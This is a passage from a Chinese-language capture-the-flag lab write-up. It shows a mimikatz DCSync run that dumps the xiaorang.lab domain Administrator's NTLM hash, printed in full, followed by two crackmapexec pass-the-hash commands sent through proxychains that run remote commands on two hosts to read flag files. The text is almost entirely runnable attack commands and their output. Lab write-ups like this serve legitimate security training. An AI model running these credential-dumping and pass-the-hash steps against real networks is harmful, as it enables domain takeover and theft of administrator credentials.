C:\Users\yuxuan\Desktop>mimikatz.exe "lsadump::dcsync /domain:xiaorang.lab /user:Administrator" exit

  .#####.   mimikatz 2.2.0 (x64) #19041 Sep 19 2022 17:44:08
 .## ^ ##.  "A La Vie, A L'Amour" - (oe.eo)
 ## / \ ##  /*** Benjamin DELPY `gentilkiwi` ( benjamin@gentilkiwi.com )
 ## \ / ##       > https://blog.gentilkiwi.com/mimikatz
 '## v ##'       Vincent LE TOUX             ( vincent.letoux@gmail.com )
  '#####'        > https://pingcastle.com / https://mysmartlogon.com ***/

mimikatz(commandline) # lsadump::dcsync /domain:xiaorang.lab /user:Administrator
[DC] 'xiaorang.lab' will be the domain
[DC] 'DC-PROGAME.xiaorang.lab' will be the DC server
[DC] 'Administrator' will be the user account
[rpc] Service  : ldap
[rpc] AuthnSvc : GSS_NEGOTIATE (9)

Object RDN           : Administrator

** SAM ACCOUNT **

SAM Username         : Administrator
Account Type         : 30000000 ( USER_OBJECT )
User Account Control : 00000200 ( NORMAL_ACCOUNT )
Account expiration   : 1601/1/1 8:00:00
Password last change : 2025/4/19 22:36:00
Object Security ID   : S-1-5-21-3623938633-4064111800-2925858365-500
Object Relative ID   : 500

Credentials:
  Hash NTLM: 04d93ffd6f5f6e4490e0de23f240a5e9
```

可以拿到域控的`system`权限，打`pth`收下剩下两个flag

`proxychains4 crackmapexec smb 172.22.6.25 -u administrator -H04d93ffd6f5f6e4490e0de23f240a5e9 -d xiaorang.lab -x "type Users\Administrator\flag\flag03.txt"`

![img](./images/16.webp)

`proxychains4 crackmapexec smb 172.22.6.12 -u administrator -H04d93ffd6f5f6e4490e0de23f240a5e9 -d xiaorang.lab -x "type Users\Administrator\flag\flag04.txt"`

![img](./images/17.webp)
